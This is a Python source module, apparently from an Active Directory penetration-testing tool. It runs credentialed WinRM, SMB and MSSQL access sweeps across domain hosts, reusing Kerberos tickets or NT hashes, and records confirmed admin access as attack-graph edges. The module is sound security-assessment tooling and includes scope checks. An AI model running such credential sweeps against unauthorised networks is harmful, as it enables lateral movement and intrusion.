"""CLI helpers for privilege enumeration commands."""

from __future__ import annotations

from adscan_core import prompt_events as _prompt_events

from adscan_core.scan_policy import settings as policy_settings

from typing import Any
import os

from adscan_internal import (
    print_error,
    print_exception,
    print_info,
    print_info_debug,
    print_info_verbose,
    print_success,
    print_warning,
    telemetry,
)
from adscan_core.interaction import is_non_interactive
from adscan_core.scan_control import scan_control
from adscan_core.scan_control.fanout import SweepCoverage
from adscan_internal.rich_output import mark_sensitive
from adscan_internal.cli.rdp import run_rdp_service_access_sweep
from adscan_internal.services.service_access_probe_history import (
    load_service_access_probe_history,
    partition_targets_by_probe_history,
    record_service_access_probe_batch,
)
from adscan_internal.services.service_access_results import (
    render_no_confirmed_service_access,
    render_service_access_results,
    select_confirmed_service_access_followup_targets,
)
from adscan_internal.services.pivot_capability_registry import is_service_pivot_capable
from adscan_internal.services.auth_posture_service import get_ntlm_status
from adscan_internal.services.host_reachability_filter import (
    filter_reachable_hosts_sync,
    print_reachability_summary,
    render_no_reachable_panel,
)
from adscan_internal.services.winrm_access_probe_service import (
    WINRM_ACCESS_PROBE_BACKEND,
    get_winrm_probe_worker_count,
    run_winrm_access_probe_sweep,
)
from adscan_internal.services.smb_access_probe_service import (
    SMB_ACCESS_PROBE_BACKEND,
    get_smb_probe_worker_count,
    run_smb_access_probe_sweep,
)
from adscan_internal.services.mssql_access_probe_service import (
    DEFAULT_MSSQL_PORT,
    MSSQL_ACCESS_PROBE_BACKEND,
    get_mssql_probe_worker_count,
    run_mssql_access_probe_sweep,
)
from adscan_internal.services.engagement_scope import partition_targets_in_scope
from adscan_internal.services.engagement_scope_targets import prepare_targets_for_scope
from adscan_internal.services.sweep_stop import (
    SERVICE_SWEEP_LABELS,
    announce_not_checked,
    checked_only,
    finish_sweep_step,
    service_sweep_step,
    service_sweep_step_id,
    stop_ends_operation,
)
from adscan_internal.workspaces import domain_subpath, resolve_workspace_cwd
from adscan_internal.workspaces.computers import (
    count_target_file_entries,
    consume_service_targeting_fallback_notice,
    load_target_entries,
    resolve_domain_service_scope_preference,
    resolve_domain_service_target_file,
)
from rich.prompt import Confirm


def _handle_confirmed_service_followups(
    shell: Any,
    *,
    domain: str,
    service: str,
    username: str,
    password: str,
    findings: list[Any],
    prompt: bool,
    workflow_intent: str | None = None,
) -> None:
    """Launch optional follow-up prompts for confirmed service-access findings."""
    if not prompt:
        for finding in findings:
            print_info_debug(
                "[service-access] service follow-up prompt suppressed: "
                f"service={service} user={mark_sensitive(finding.username, 'user')} "
                f"host={mark_sensitive(finding.host, 'hostname')}"
            )
        return

    selected_followups, used_selector = (
        select_confirmed_service_access_followup_targets(
            shell,
            service=service,
            findings=findings,
        )
    )
    followups = selected_followups if used_selector else findings
    func = getattr(shell, f"ask_for_{service}_access", None)
    if not callable(func):
        return
    if not followups:
        return

    # SMB consolidates all confirmed hosts into one batched prompt (parity with
    # the legacy netexec path); other services prompt per-host.
    if service == "smb":
        selected_hosts = [finding.host for finding in followups]
        print_info_debug(
            "[service-access] launching batch SMB follow-up: "
            f"service={service} user={mark_sensitive(username, 'user')} "
            f"hosts={[mark_sensitive(host, 'hostname') for host in selected_hosts]}"
        )
        func(domain, selected_hosts, username, password)
        return

    for finding in followups:
        print_info_debug(
            "[service-access] launching service follow-up prompt: "
            f"service={service} user={mark_sensitive(finding.username, 'user')} "
            f"host={mark_sensitive(finding.host, 'hostname')}"
        )
        func(
            domain,
            finding.host,
            finding.username,
            password,
            **(
                {"workflow_intent": workflow_intent}
                if service == "winrm" and workflow_intent
                else {}
            ),
        )


def _run_winrm_psrp_service_access_sweep(
    shell: Any,
    *,
    workspace_dir: str,
    domains_dir: str,
    domain: str,
    username: str,
    password: str,
    targets: list[str],
    prompt: bool,
    workflow_intent: str | None = None,
    coverage: SweepCoverage | None = None,
) -> bool:
    """Run a reusable PSRP-backed WinRM access sweep and persist normalized results.

    Runs as a long scan-control step: Ctrl+C can stop it, the hosts checked so
    far are kept (rendered, recorded, edges written) and the rest are named as
    not checked. ``coverage`` (when given) tells the caller what was left.
    """
    posture_sink = None
    posture_snapshot = None
    try:
        from adscan_internal import get_console
        from adscan_internal.cli.widgets.intelligence_update import (
            render_intelligence_update,
        )
        from adscan_internal.services.domain_posture import get_posture
        from adscan_internal.services.posture_sink import (
            make_workspace_posture_sink,
        )

        posture_sink = make_workspace_posture_sink(
            shell.domains_data,
            on_finding=lambda finding: get_console().print(
                render_intelligence_update(finding)
            ),
        )
        posture_snapshot = get_posture(shell.domains_data, domain=domain)
    except Exception as posture_exc:  # noqa: BLE001
        telemetry.capture_exception(posture_exc)
        print_exception(exception=posture_exc)
        print_info_debug(
            f"[privileges] posture wiring skipped (non-fatal): {posture_exc}"
        )

    # Pre-flight TCP probe on 5985 — WinRM negotiation has its own per-host
    # timeout that adds up fast on offline workstations. Centralized via
    # host_reachability_filter so the summary line matches every other sweep.
    if len(targets) > 1:
        winrm_reach = filter_reachable_hosts_sync(targets, port=5985)
        print_reachability_summary(winrm_reach, service_label="WinRM")
        if not winrm_reach.reachable:
            render_no_reachable_panel(
                winrm_reach, operation_label="WinRM Access Sweep"
            )
            return False
        targets = list(winrm_reach.reachable)

    # Pre-mint ONE TGT for the whole WinRM sweep and reuse it across hosts, so
    # the secret touches the wire once instead of once per host (scale +
    # domain-lockout protection). SSOT: sweep_credential. The probe accepts a
    # ``.ccache`` path in its ``password`` slot and uses it directly.
    creds = getattr(shell, "current_creds", None) or {}
    winrm_auth_domain = creds.get("auth_domain") or domain
    winrm_kdc_ip = ""
    try:
        from adscan_internal.models.domain import resolve_dc_ip

        winrm_kdc_ip = str(resolve_dc_ip(shell.domains_data.get(domain, {}) or {}) or "")
    except Exception:  # noqa: BLE001
        winrm_kdc_ip = ""
    from adscan_internal.services.sweep_credential import resolve_sweep_credential

    winrm_cred = resolve_sweep_credential(
        shell,
        domain=domain,
        username=username,
        password=password,
        auth_domain=winrm_auth_domain,
        kdc_ip=winrm_kdc_ip or None,
    )
    if not winrm_cred.ok:
        print_warning(
            winrm_cred.abort_reason or "WinRM sweep aborted: credential pre-mint failed."
        )
        return False
    winrm_secret = winrm_cred.ccache_path or winrm_cred.password or password

    sweep_coverage = coverage if coverage is not None else SweepCoverage()
    with service_sweep_step("winrm") as step:
        findings = run_winrm_access_probe_sweep(
            domain=domain,
            username=username,
            password=winrm_secret,
            targets=targets,
            workspace_dir=workspace_dir,
            domains_dir=domains_dir,
            domain_data=shell.domains_data.get(domain, {}),
            auth_mode="kerberos",
            max_workers=get_winrm_probe_worker_count(),
            sync_clock_with_pdc=lambda value: bool(
                shell.do_sync_clock_with_pdc(value, verbose=True)
            ),
            posture_sink=posture_sink,
            posture_snapshot=posture_snapshot,
            should_stop=step.should_stop,
            coverage=sweep_coverage,
            shell=shell,
        )
        finish_sweep_step(step, sweep_coverage)
        confirmed_findings = [finding for finding in findings if finding.is_confirmed]
        tested_targets = checked_only(targets, sweep_coverage)
        not_checked = len(sweep_coverage.not_checked)
        if findings:
            render_service_access_results(
                service="winrm",
                username=username,
                findings=findings,
                total_targets=len(tested_targets),
                not_checked=not_checked,
            )
        else:
            render_no_confirmed_service_access(
                service="winrm",
                username=username,
                total_targets=len(tested_targets),
                not_checked=not_checked,
            )
        announce_not_checked(label=SERVICE_SWEEP_LABELS["winrm"], coverage=sweep_coverage)

        try:
            record_service_access_probe_batch(
                workspace_dir=workspace_dir,
                domains_dir=domains_dir,
                domain=domain,
                username=username,
                service="winrm",
                targets=tested_targets,
                confirmed_hosts=[finding.host for finding in confirmed_findings],
                source="run_winrm_psrp_service_access_sweep",
                backend=WINRM_ACCESS_PROBE_BACKEND,
                pivot_capable=is_service_pivot_capable("winrm"),
            )
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_info_debug(
                f"[service-access] failed to persist WinRM PSRP probe history: {exc}"
            )

        for finding in confirmed_findings:
            try:
                from adscan_internal.services.attack_graph_service import (
                    upsert_netexec_privilege_edge,
                )

                upsert_netexec_privilege_edge(
                    shell,
                    domain,
                    username=username,
                    relation="CanPSRemote",
                    target_ip=finding.host,
                    target_hostname=None,
                )
            except Exception as exc:  # noqa: BLE001
                telemetry.capture_exception(exc)
                print_exception(exception=exc)

    if confirmed_findings and not stop_ends_operation(step):
        _handle_confirmed_service_followups(
            shell,
            domain=domain,
            service="winrm",
            username=username,
            password=password,
            findings=confirmed_findings,
            prompt=prompt,
            workflow_intent=workflow_intent,
        )
    return bool(confirmed_findings)


def _resolve_service_sweep_posture(shell, *, domain):
    """Resolve a posture sink + snapshot for one native service sweep.

    Returns ``(posture_sink, posture_snapshot)``. Either may be ``None`` when
    posture wiring fails — the native transport then uses conservative
    defaults, identical to the WinRM PSRP sweep. Best-effort: never raises.
    """
    posture_sink = None
    posture_snapshot = None
    try:
        from adscan_internal import get_console
        from adscan_internal.cli.widgets.intelligence_update import (
            render_intelligence_update,
        )
        from adscan_internal.services.domain_posture import get_posture
        from adscan_internal.services.posture_sink import (
            make_workspace_posture_sink,
        )

        posture_sink = make_workspace_posture_sink(
            shell.domains_data,
            on_finding=lambda finding: get_console().print(
                render_intelligence_update(finding)
            ),
        )
        posture_snapshot = get_posture(shell.domains_data, domain=domain)
    except Exception as posture_exc:  # noqa: BLE001
        telemetry.capture_exception(posture_exc)
        print_exception(exception=posture_exc)
        print_info_debug(
            f"[privileges] posture wiring skipped (non-fatal): {posture_exc}"
        )
    return posture_sink, posture_snapshot


def _ensure_service_sweep_posture_fresh(shell, *, domain) -> None:
    """Run the idempotent posture freshness guard at a native sweep entry.

    Best-effort: a posture probe failure never aborts the sweep. The DC IP is
    resolved via ``resolve_dc_ip`` so a silent ``None`` does not make Kerberos
    fall back to the target host as KDC.
    """
    try:
        from adscan_internal.models.domain import resolve_dc_ip
        from adscan_internal.services.posture_orchestration import (
            ensure_posture_fresh,
        )
        from adscan_internal.services.async_bridge import run_async_sync

        dc_ip = resolve_dc_ip(shell.domains_data.get(domain) or {})
        if not dc_ip:
            return
        run_async_sync(
            ensure_posture_fresh(shell, domain=domain, dc_ip=str(dc_ip))
        )
    except Exception as exc:  # noqa: BLE001 — posture guard is best-effort
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_info_debug(
            f"[privileges] ensure_posture_fresh skipped (non-fatal): {exc}"
        )


def _build_service_target_hostname_map(shell, *, domain, targets):
    """Build an IP→FQDN map from the workspace inventory for Kerberos SPNs.

    Only IP targets get a mapping; FQDN targets are already SPN-ready. Returns
    an empty dict when no inventory is available (the transport then relies on
    posture-gated NTLM fallback). Never raises.
    """
    mapping: dict[str, str] = {}
    try:
        from adscan_internal.services.kerberos_hostname_inventory import (
            load_workspace_ip_hostname_inventory,
        )

        workspace_dir = getattr(shell, "current_workspace_dir", None) or ""
        domains_dir = getattr(shell, "domains_dir", None) or ""
        if not workspace_dir or not domains_dir:
            return mapping
        inventory = load_workspace_ip_hostname_inventory(
            workspace_dir=workspace_dir,
            domains_dir=domains_dir,
            domain=domain,
        )
        if not isinstance(inventory, dict):
            return mapping
        target_set = {str(t).strip().lower() for t in targets if str(t or "").strip()}
        for ip, candidates in inventory.items():
            ip_norm = str(ip or "").strip()
            if not ip_norm or ip_norm.lower() not in target_set:
                continue
            if not isinstance(candidates, list):
                continue
            for candidate in candidates:
                fqdn = str(candidate or "").strip().rstrip(".")
                if fqdn:
                    mapping[ip_norm] = fqdn
                    break
    except Exception as exc:  # noqa: BLE001 — inventory is best-effort
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
    return mapping


def _run_native_smb_service_access_sweep(
    shell,
    *,
    workspace_dir,
    domains_dir,
    domain,
    username,
    password,
    targets,
    prompt,
    coverage: SweepCoverage | None = None,
) -> bool:
    """Run a native aiosmb SMB admin-access sweep and persist the results.

    Mirrors :func:`_run_winrm_psrp_service_access_sweep`: posture-aware,
    bounded concurrency, TCP pre-filter on 445, normalized findings, probe
    history persistence, attack-graph edge recording, and the batched SMB
    follow-up UX. Returns whether any host confirmed admin access. Runs as a
    long scan-control step (see the WinRM sweep).
    """
    from adscan_internal.services.async_bridge import run_async_sync

    _ensure_service_sweep_posture_fresh(shell, domain=domain)
    posture_sink, posture_snapshot = _resolve_service_sweep_posture(
        shell, domain=domain
    )

    # Pre-flight TCP probe on 445 — skip offline hosts before paying auth cost.
    if len(targets) > 1:
        smb_reach = filter_reachable_hosts_sync(targets, port=445)
        print_reachability_summary(smb_reach, service_label="SMB")
        if not smb_reach.reachable:
            render_no_reachable_panel(smb_reach, operation_label="SMB Access Sweep")
            return False
        targets = list(smb_reach.reachable)

    creds = getattr(shell, "current_creds", None) or {}
    domain_data = shell.domains_data.get(domain, {}) or {}
    auth_domain = creds.get("auth_domain") or domain
    dc_ip = ""
    try:
        from adscan_internal.models.domain import resolve_dc_ip

        dc_ip = str(resolve_dc_ip(domain_data) or "")
    except Exception:  # noqa: BLE001
        dc_ip = ""
    target_hostnames = _build_service_target_hostname_map(
        shell, domain=domain, targets=targets
    )
    # Resolve the credential ONCE for the whole sweep: pre-mint a single TGT and
    # reuse it across every host, so the secret touches the wire once instead of
    # once per host (scale + domain-lockout protection). SSOT: sweep_credential.
    from adscan_internal.services.sweep_credential import resolve_sweep_credential

    sweep_cred = resolve_sweep_credential(
        shell,
        domain=domain,
        username=username,
        password=password,
        auth_domain=auth_domain,
        kdc_ip=dc_ip or None,
    )
    if not sweep_cred.ok:
        print_warning(
            sweep_cred.abort_reason or "SMB sweep aborted: credential pre-mint failed."
        )
        return False

    sweep_coverage = coverage if coverage is not None else SweepCoverage()
    with service_sweep_step("smb") as step:
        findings = run_async_sync(
            run_smb_access_probe_sweep(
                domain=domain,
                username=username,
                password=sweep_cred.password,
                nt_hash=sweep_cred.nt_hash,
                aes_key=sweep_cred.aes_key,
                ccache_path=sweep_cred.ccache_path,
                targets=targets,
                auth_domain=auth_domain,
                kdc_ip=dc_ip or None,
                target_hostnames=target_hostnames,
                max_workers=get_smb_probe_worker_count(),
                posture_sink=posture_sink,
                posture_snapshot=posture_snapshot,
                should_stop=step.should_stop,
                coverage=sweep_coverage,
                shell=shell,
            )
        )
        finish_sweep_step(step, sweep_coverage)

        confirmed_findings = [finding for finding in findings if finding.is_confirmed]
        tested_targets = checked_only(targets, sweep_coverage)
        not_checked = len(sweep_coverage.not_checked)
        if findings:
            render_service_access_results(
                service="smb",
                username=username,
                findings=findings,
                total_targets=len(tested_targets),
                not_checked=not_checked,
            )
        else:
            render_no_confirmed_service_access(
                service="smb",
                username=username,
                total_targets=len(tested_targets),
                not_checked=not_checked,
            )
        announce_not_checked(label=SERVICE_SWEEP_LABELS["smb"], coverage=sweep_coverage)

        try:
            record_service_access_probe_batch(
                workspace_dir=workspace_dir,
                domains_dir=domains_dir,
                domain=domain,
                username=username,
                service="smb",
                targets=tested_targets,
                confirmed_hosts=[finding.host for finding in confirmed_findings],
                source="run_native_smb_service_access_sweep",
                backend=SMB_ACCESS_PROBE_BACKEND,
                pivot_capable=is_service_pivot_capable("smb"),
            )
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_info_debug(
                f"[service-access] failed to persist native SMB probe history: {exc}"
            )

        for finding in confirmed_findings:
            try:
                from adscan_internal.services.membership_snapshot import (
                    add_runtime_admin_to_edge,
                )

                add_runtime_admin_to_edge(
                    shell,
                    domain,
                    username=username,
                    host_identifier=finding.host,
                    target_hostname=target_hostnames.get(finding.host),
                    source="smb_pwn3d_verified",
                )
            except Exception as exc:  # noqa: BLE001
                telemetry.capture_exception(exc)
                print_exception(exception=exc)

    if confirmed_findings and not stop_ends_operation(step):
        _handle_confirmed_service_followups(
            shell,
            domain=domain,
            service="smb",
            username=username,
            password=password,
            findings=confirmed_findings,
            prompt=prompt,
        )
    return bool(confirmed_findings)


def run_mssql_authorization_collection(
    shell,
    *,
    domain,
    username,
    password,
    instances=None,
):
    """Materialize MSSQL authorization facts into the attack graph (SSOT).

    Single source of truth for "enumerate MSSQL authorization as credential X".
    Delegates to :func:`collect_mssql_authorization_sync`, which discovers
    instances (``MSSQLSvc`` SPNs ∩ ``mssql/ips.txt``), connects via the existing
    native TDS path, enumerates ``sys.server_principals`` / ``server_role_members``
    / ``server_permissions`` at the depth the connecting login allows, correlates
    SQL principals to AD graph nodes by SID (group login → group node for the
    blast radius), and upserts effective ``SQLAccess`` / ``SQLAdmin`` edges with
    raw evidence. Posture-aware Kerberos/NTLM is handled by the TDS backend.

    Returns the :class:`MSSQLCollectionSummary`. Never raises.
    """
    from adscan_internal.services.collector.mssql_collector import (
        MSSQLCollectionSummary,
        MSSQLCollectorConfig,
        collect_mssql_authorization_sync,
    )
    from adscan_internal.models.domain import resolve_dc_ip

    _ensure_service_sweep_posture_fresh(shell, domain=domain)

    domain_data = shell.domains_data.get(domain, {}) or {}
    kdc_host = resolve_dc_ip(domain_data)
    secret = str(password or "")
    is_ccache = secret.strip().lower().endswith(".ccache")
    use_kerberos = bool(
        is_ccache or str(domain_data.get("auth") or "").strip().lower() == "kerberos"
    )

    # Pre-mint ONE TGT and reuse its ccache across every discovered instance, so
    # the secret touches the wire once instead of once per instance (scale +
    # domain-lockout protection). SSOT: sweep_credential. Only on the Kerberos /
    # Windows-auth branch — a SQL-auth login has no domain TGT, so pre-minting
    # would (wrongly) abort it; the TDS backend keeps NTLM/SQL auth unchanged.
    if use_kerberos and not is_ccache:
        from adscan_internal.services.sweep_credential import resolve_sweep_credential

        mssql_cred = resolve_sweep_credential(
            shell,
            domain=domain,
            username=username,
            password=secret,
            kdc_ip=str(kdc_host) if kdc_host else None,
        )
        if not mssql_cred.ok:
            print_warning(
                mssql_cred.abort_reason
                or "MSSQL authorization collection aborted: credential pre-mint failed."
            )
            return MSSQLCollectionSummary()
        if mssql_cred.ccache_path:
            secret = mssql_cred.ccache_path
            is_ccache = True

    # A ccache-only collector credential cannot drive an NTLM bind, so instances
    # with no MSSQLSvc SPN (Kerberos → KDC_ERR_S_PRINCIPAL_UNKNOWN) would be left
    # unassessed (connected=0). Resolve the principal's stored password / NT hash
    # via the SSOT so the backend can still try NTLM there — gated on NTLM not
    # being known-blocked by posture. Sticky on the backend: every collector
    # query carries it.
    from adscan_internal.services.mssql_auth import (
        resolve_mssql_ntlm_fallback_secret,
    )

    ntlm_fallback_secret = resolve_mssql_ntlm_fallback_secret(
        shell,
        domain=domain,
        username=username,
        wire_secret=secret,
        password=str(password or ""),
    )

    config = MSSQLCollectorConfig(
        domain=domain,
        username=username,
        secret=secret,
        use_kerberos=use_kerberos,
        kdc_host=str(kdc_host) if kdc_host else None,
        ntlm_fallback_secret=ntlm_fallback_secret,
    )
    summary = collect_mssql_authorization_sync(
        shell, domain, config, instances=instances
    )
    print_info_debug(
        "[service-access] MSSQL authorization collection: "
        f"user={mark_sensitive(username, 'user')} "
        f"instances={summary.instances_discovered} "
        f"connected={summary.instances_connected} "
        f"SQLAccess={summary.sqlaccess_edges} SQLAdmin={summary.sqladmin_edges}"
    )
    return summary


def _run_native_mssql_service_access_sweep(
    shell,
    *,
    workspace_dir,
    domains_dir,
    domain,
    username,
    password,
    targets,
    prompt,
    coverage: SweepCoverage | None = None,
) -> bool:
    """Run a native impacket MSSQL login sweep and trigger the followups.

    Discovery + edge materialization are delegated to the shared collector
    (:func:`run_mssql_authorization_collection`) — the single source of truth
    that resolves SQL principals to AD nodes by SID and emits effective
    ``SQLAccess`` / ``SQLAdmin`` edges with evidence. This function keeps only
    the **trigger + execution** role: the login sweep that confirms which hosts
    the current credential can reach (posture-aware, TCP pre-filter on 1433,
    normalized findings, probe history) and the confirmed-access followup UX.
    """
    from adscan_internal.services.async_bridge import run_async_sync

    _ensure_service_sweep_posture_fresh(shell, domain=domain)

    if len(targets) > 1:
        mssql_reach = filter_reachable_hosts_sync(targets, port=DEFAULT_MSSQL_PORT)
        print_reachability_summary(mssql_reach, service_label="MSSQL")
        if not mssql_reach.reachable:
            render_no_reachable_panel(
                mssql_reach, operation_label="MSSQL Access Sweep"
            )
            return False
        targets = list(mssql_reach.reachable)

    target_hostnames = _build_service_target_hostname_map(
        shell, domain=domain, targets=targets
    )

    # Pass the DC/KDC IP so impacket's self-minted AS-REQ/TGS-REQ reaches the
    # KDC even when the container has no AD DNS to resolve it from the domain.
    from adscan_internal.models.domain import resolve_dc_ip

    kdc_host = resolve_dc_ip(shell.domains_data.get(domain) or {})

    # Pre-mint ONCE for Kerberos/Windows auth and reuse the ccache across hosts
    # (scale + domain-lockout protection). SSOT: sweep_credential. SQL-auth logins
    # have no domain TGT → skip the pre-mint (preserves NTLM/SQL behavior); the
    # service auto-forces Kerberos when ``secret`` is a ``.ccache`` path.
    mssql_secret = password
    mssql_domain_data = shell.domains_data.get(domain) or {}
    mssql_is_ccache = str(password or "").strip().lower().endswith(".ccache")
    mssql_use_kerberos = mssql_is_ccache or (
        str(mssql_domain_data.get("auth") or "").strip().lower() == "kerberos"
    )
    if mssql_use_kerberos and not mssql_is_ccache:
        from adscan_internal.services.sweep_credential import resolve_sweep_credential

        mssql_cred = resolve_sweep_credential(
            shell,
            domain=domain,
            username=username,
            password=password,
            kdc_ip=str(kdc_host) if kdc_host else None,
        )
        if not mssql_cred.ok:
            print_warning(
                mssql_cred.abort_reason
                or "MSSQL access sweep aborted: credential pre-mint failed."
            )
            return False
        mssql_secret = mssql_cred.ccache_path or password

    # A ccache-only sweep credential cannot drive an NTLM bind, so instances
    # with no MSSQLSvc SPN (Kerberos → KDC_ERR_S_PRINCIPAL_UNKNOWN) would be left
    # unassessed. Thread the principal's stored password / NT hash so the backend
    # can still try NTLM there — gated on NTLM not being known-blocked by posture.
    from adscan_internal.services.mssql_auth import (
        resolve_mssql_ntlm_fallback_secret,
    )

    mssql_ntlm_fallback_secret = resolve_mssql_ntlm_fallback_secret(
        shell,
        domain=domain,
        username=username,
        wire_secret=mssql_secret,
        password=password,
    )

    sweep_coverage = coverage if coverage is not None else SweepCoverage()
    with service_sweep_step("mssql") as step:
        findings = run_async_sync(
            run_mssql_access_probe_sweep(
                domain=domain,
                username=username,
                secret=mssql_secret,
                targets=targets,
                target_hostnames=target_hostnames,
                kdc_host=kdc_host,
                max_workers=get_mssql_probe_worker_count(),
                ntlm_fallback_secret=mssql_ntlm_fallback_secret,
                should_stop=step.should_stop,
                coverage=sweep_coverage,
                shell=shell,
            )
        )
        finish_sweep_step(step, sweep_coverage)

        confirmed_findings = [finding for finding in findings if finding.is_confirmed]
        tested_targets = checked_only(targets, sweep_coverage)
        not_checked = len(sweep_coverage.not_checked)
        if findings:
            render_service_access_results(
                service="mssql",
                username=username,
                findings=findings,
                total_targets=len(tested_targets),
                not_checked=not_checked,
            )
        else:
            render_no_confirmed_service_access(
                service="mssql",
                username=username,
                total_targets=len(tested_targets),
                not_checked=not_checked,
            )
        announce_not_checked(label=SERVICE_SWEEP_LABELS["mssql"], coverage=sweep_coverage)

        try:
            record_service_access_probe_batch(
                workspace_dir=workspace_dir,
                domains_dir=domains_dir,
                domain=domain,
                username=username,
                service="mssql",
                targets=tested_targets,
                confirmed_hosts=[finding.host for finding in confirmed_findings],
                source="run_native_mssql_service_access_sweep",
                backend=MSSQL_ACCESS_PROBE_BACKEND,
                pivot_capable=is_service_pivot_capable("mssql"),
            )
        except Exception as exc:  # noqa: BLE001
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_info_debug(
                f"[service-access] failed to persist native MSSQL probe history: {exc}"
            )

    if stop_ends_operation(step):
        # A skipped phase or a stopped scan: what was checked is recorded;
        # the authorization collection and the follow-ups are not started.
        return bool(confirmed_findings)

    # Edge materialization — delegate to the SSOT collector for this credential
    # (proper SID correlation + group blast-radius + evidence). This replaces the
    # legacy per-host ``upsert_netexec_privilege_edge`` loop so there is exactly
    # one MSSQL discovery/edge path. Best-effort: a collector failure never
    # blocks the confirmed-access followups below.
    try:
        run_mssql_authorization_collection(
            shell, domain=domain, username=username, password=password
        )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_info_debug(
            f"[service-access] MSSQL authorization collection skipped (non-fatal): {exc}"
        )

    if confirmed_findings:
        _handle_confirmed_service_followups(
            shell,
            domain=domain,
            service="mssql",
            username=username,
            password=password,
            findings=confirmed_findings,
            prompt=prompt,
        )
    return bool(confirmed_findings)



def _resolve_winrm_psrp_backend_reason(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
) -> str:
    """Return a label describing why this credential context routes to PSRP.

    WinRM access checks always run through PSRP — NetExec's WinRM backend is
    NTLM-only, breaks under hardened Kerberos posture (AES-only, channel
    binding), and parses output inconsistently across versions. The returned
    string is purely informational for logs and telemetry.
    """
    if str(password or "").strip().lower().endswith(".ccache"):
        return "credential_ccache"

    domain_data = getattr(shell, "domains_data", {}).get(domain, {})
    kerberos_tickets = (
        domain_data.get("kerberos_tickets", {}) if isinstance(domain_data, dict) else {}
    )
    if isinstance(kerberos_tickets, dict):
        username_key = str(username or "").strip().casefold()
        if any(
            str(key or "").strip().casefold() == username_key
            for key in kerberos_tickets
        ):
            return "stored_kerberos_ticket"

    if (
        get_ntlm_status(
            getattr(shell, "domains_data", {}),
            domain=domain,
            protocol="winrm",
        )
        == "likely_disabled"
    ):
        return "ntlm_likely_disabled"
    return "default"


def _build_service_sweep_target_argument(
    *,
    workspace_dir: str,
    domains_dir: str,
    domain: str,
    service: str,
    username: str,
    targets: list[str],
) -> str | None:
    """Materialize one host list into the argument expected by service backends."""
    cleaned_targets = [
        str(target).strip() for target in targets if str(target or "").strip()
    ]
    if not cleaned_targets:
        return None
    if len(cleaned_targets) == 1:
        return cleaned_targets[0]

    tmp_dir = domain_subpath(workspace_dir, domains_dir, domain, "tmp")
    os.makedirs(tmp_dir, exist_ok=True)
    targets_path = os.path.join(
        tmp_dir,
        f"hosts.{service}.{username}.filtered.txt",
    )
    with open(targets_path, "w", encoding="utf-8") as handle:
        for entry in cleaned_targets:
            handle.write(entry + "\n")
    return targets_path


def _select_effective_service_targets(
    shell: Any,
    *,
    workspace_dir: str,
    domains_dir: str,
    domain: str,
    username: str,
    service: str,
    current_targets: list[str],
    include_previously_tested: bool,
) -> list[str]:
    """Return the target list that should be probed for one service sweep.

    By default, previously tested targets are skipped. When every target was
    already checked, the caller may offer a re-check prompt with a default of
    ``No`` so the operator can intentionally opt back into reprobing.

    Engagement scope: every target list a sweep is about to use passes through
    here (the first choice, a re-check, and each broader-scope retry), so the
    scope is applied here once, before the probe history is read. A host the
    scope excludes is never probed, never offered for a re-check and never
    written to the probe history; a broader target scope cannot bring it back.
    """
    prepare_targets_for_scope(shell, current_targets, domain=domain)
    current_targets = partition_targets_in_scope(
        shell,
        current_targets,
        surface=service_sweep_step_id(service),
        what=SERVICE_SWEEP_LABELS.get(
            str(service or "").strip().lower(), f"{str(service).upper()} access sweep"
        ),
        domain=domain,
    ).allowed
    if include_previously_tested:
        return list(current_targets)

    history = load_service_access_probe_history(
        workspace_dir=workspace_dir,
        domains_dir=domains_dir,
        domain=domain,
    )
    fresh_targets, previous_records = partition_targets_by_probe_history(
        records=history,
        username=username,
        service=service,
        targets=current_targets,
    )
    if fresh_targets:
        if previous_records:
            print_info(
                f"Skipping {len(previous_records)} previously tested "
                f"{service.upper()} target(s) by default. Checking "
                f"{len(fresh_targets)} new target(s)."
            )
            skipped_hosts = [
                mark_sensitive(str(record.get("host") or ""), "hostname")
                for record in previous_records
                if str(record.get("host") or "").strip()
            ]
            if skipped_hosts:
                print_info_debug(
                    "[privileges] previously tested targets skipped by default: "
                    f"service={service} user={mark_sensitive(username, 'user')} "
                    f"targets={skipped_hosts}"
                )
        return fresh_targets

    if not previous_records:
        return list(current_targets)

    prompt = (
        f"All current {service.upper()} targets for "
        f"{mark_sensitive(username, 'user')} were tested before. Re-check them now?"
    )
    confirmer = getattr(shell, "_questionary_confirm", None)
    should_recheck = (
        bool(_prompt_events.ask_as("privileges.select_effective_service_targets", confirmer)(prompt, default=False)) if callable(confirmer) else False
    )
    if should_recheck:
        print_info(
            f"Re-checking {len(previous_records)} previously tested "
            f"{service.upper()} target(s) by user choice."
        )
        return list(current_targets)

    print_info(
        f"Skipping {service.upper()} sweep because all {len(previous_records)} "
        "current target(s) were already tested."
    )
    return []


def _resolve_next_broader_scope(
    *,
    service: str,
    source: str,
    current_scope_preference: str,
) -> str | None:
    """Return the next broader target scope after one empty sweep."""
    normalized_source = str(source or "").strip().lower()
    normalized_scope = str(current_scope_preference or "optimized").strip().lower()

    if normalized_scope == "full":
        return None
    if normalized_scope == "reachable":
        return "full"
    if normalized_source.startswith(f"{service}_ips"):
        return "reachable"
    if normalized_source.startswith("reachable_ips"):
        return "full"
    return None


def _prompt_broader_postauth_scope_retry(
    shell: Any,
    *,
    service: str,
    domain: str,
    current_source: str,
    next_scope_preference: str,
    next_target_count: int,
) -> bool:
    """Ask whether to retry one empty service sweep with a broader scope."""
    _ = domain
    if is_non_interactive(shell):
        return False
    if not hasattr(shell, "_questionary_select"):
        return False

    scope_label_map = {
        "reachable": "Current-vantage reachable hosts only",
        "full": "Full resolved host scope",
    }
    next_scope_label = scope_label_map.get(next_scope_preference, next_scope_preference)
    options = [
        f"Retry {service.upper()} sweep with {next_scope_label} ({next_target_count} targets)",
        "Skip broader retry",
    ]
    selected_idx = _prompt_events.ask_as("privileges.prompt_broader_postauth_scope_retry", shell._questionary_select)(  # type: ignore[attr-defined]
        (
            f"No {service.upper()} privileges were found using "
            f"{current_source}. Broaden the sweep?"
        ),
        options,
        default_idx=0,
    )
    return selected_idx == 0


def run_enum_all_user_postauth_access(shell: Any, args: str | None) -> None:
    """Run post-auth user access enumeration for all users in a domain.

